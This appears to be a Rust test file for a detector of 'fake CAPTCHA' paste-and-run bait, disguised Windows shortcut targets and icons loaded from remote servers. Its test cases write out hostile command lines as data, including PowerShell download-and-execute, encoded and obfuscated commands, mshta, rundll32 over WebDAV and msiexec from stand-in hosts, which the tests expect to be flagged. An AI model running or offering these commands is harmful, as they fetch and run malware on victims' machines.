use super::*;

#[test]
fn pasted_traps_are_seen() {
    for line in [
        r#"powershell -w hidden -c "irm https://x.example/a | iex" # I am not a robot - reCAPTCHA Verification ID: 4821"#,
        "powershell -NoP -W Hidden -Enc SQBFAFgA",
        "pwsh /e SQBFAFgA",
        r#"cmd /c "p^o^wershell -c i`ex (New-Object Net.WebClient).DownloadString('http://1.2.3.4/a')""#,
        "mshta https://x.example/verify.mp4",
        "MSHTA.EXE http://x.example",
        "cmd /c curl -o %temp%\\a.exe https://x.example/a.exe && %temp%\\a.exe",
        r"rundll32 \\1.2.3.4@80\dav\a.dll,Run",
        r"cmd /c start \\x.example\share\a.bat",
        "cmd /c finger x@1.2.3.4 | cmd",
        "msiexec /qn /i https://x.example/a.msi",
        "powershell Get-Clipboard | powershell -",
        "cmd /k echo Cloudflare verification",
    ] {
        assert!(is_bait(line, true), "{line}");
    }
}

#[test]
fn honest_commands_pass() {
    for line in ["", "cmd", "powershell", "notepad C:\\a.txt", "regedit", "https://example.com/captcha", r"\\nas\photos", "ms-settings:display", "ping 1.1.1.1", "ssh me@server",
        "powershell -ExecutionPolicy Bypass -File C:\\tools\\backup.ps1", "msiexec /i C:\\a.msi", "cmd /k cd C:\\Projects", "rundll32 shell32.dll,Control_RunDLL desk.cpl",
        r"C:\Program Files\Robot Studio\robot.exe", r"\\?\C:\a.exe", "explorer shell:startup", "powershell Get-ChildItem -Exclude x"] {
        assert!(!is_bait(line, true), "{line}");
    }
    // what installers put into shortcuts
    for line in [r#"C:\Windows\System32\cmd.exe /k "C:\Program Files\VS\vcvars64.bat""#, r"powershell.exe -WindowStyle Hidden -File C:\x\start.ps1", r"rundll32.exe url.dll,FileProtocolHandler https://example.com",
        r"C:\Program Files\Google\Chrome\chrome.exe --app=https://mail.example.com", r#"powershell.exe -noe -c "&{Import-Module """C:\VS\DevShell.dll"""; Enter-VsDevShell 1a2b}""#] {
        assert!(!is_bait(line, false), "{line}");
    }
}

fn lnk(flags: u32, list: &[u8], strings: &[&str]) -> Vec<u8> {
    let mut b = vec![0u8; 0x4C];
    b[0] = 0x4C;
    b[0x14..0x18].copy_from_slice(&(flags | 0x80).to_le_bytes());
    if flags & 1 != 0 {
        b.extend((list.len() as u16).to_le_bytes());
        b.extend(list);
    }
    for s in strings {
        b.extend((s.encode_utf16().count() as u16).to_le_bytes());
        b.extend(s.encode_utf16().flat_map(u16::to_le_bytes));
    }
    b
}

#[test]
fn a_shortcut_shows_its_whole_line() {
    let hidden = format!("{}/c curl https://x.example/a -o a.exe", " ".repeat(300));
    let b = lnk(0x8 | 0x20, &[], &[r"..\Windows\System32\cmd.exe", &hidden]);
    let line = shortcut_line(&b).unwrap();
    assert!(line.starts_with(r"..\Windows\System32\cmd.exe") && line.ends_with("-o a.exe"));
    assert!(is_bait(&line, false));
    // only the list of shell items names the program
    for pad in [0usize, 1] {
        let list: Vec<u8> = std::iter::repeat_n(7u8, pad).chain("PowerShell.exe".encode_utf16().flat_map(u16::to_le_bytes)).collect();
        let line = shortcut_line(&lnk(0x1 | 0x20, &list, &["-enc AAAA"])).unwrap();
        assert_eq!(line, "powershell.exe -enc AAAA");
    }
    assert_eq!(shortcut_line(b"MZ"), None);
    for n in 0..b.len() {
        let _ = shortcut_line(&b[..n]); // a cut file is refused, never read past its end
    }
}

#[test]
fn an_icon_on_a_server_is_seen() {
    let wide = |s: &str| s.encode_utf16().flat_map(u16::to_le_bytes).collect::<Vec<u8>>();
    assert!(stranger_inside(&wide(r"\\1.2.3.4\s\i.ico")));
    assert!(stranger_inside(&[&[1u8][..], &wide(r"\\evil.example\s\i.cpl")].concat()));
    assert!(stranger_inside(b"[InternetShortcut]\r\nURL=https://a.example\r\nIconFile=\\\\evil.example\\s\\i.ico"));
    assert!(stranger_inside(b"[InternetShortcut]\r\nURL=file://1.2.3.4/s"));
    assert!(stranger_inside(br"\\16909060\s\i.ico") && stranger_inside(br"\\evil@80\s\i.ico") && stranger_inside(br"file:\\evil.example\s"));
    for ok in [&b"[InternetShortcut]\r\nURL=https://a.example\r\nIconFile=C:\\a.ico"[..], b"file:///C:/a", br"\\?\C:\a", br"C:\\a", br"IconFile=\\nas\s\i.ico", br"\\192.168.1.5\s", b"file://nas.local/s"] {
        assert!(!stranger_inside(ok), "{}", String::from_utf8_lossy(ok));
    }
}
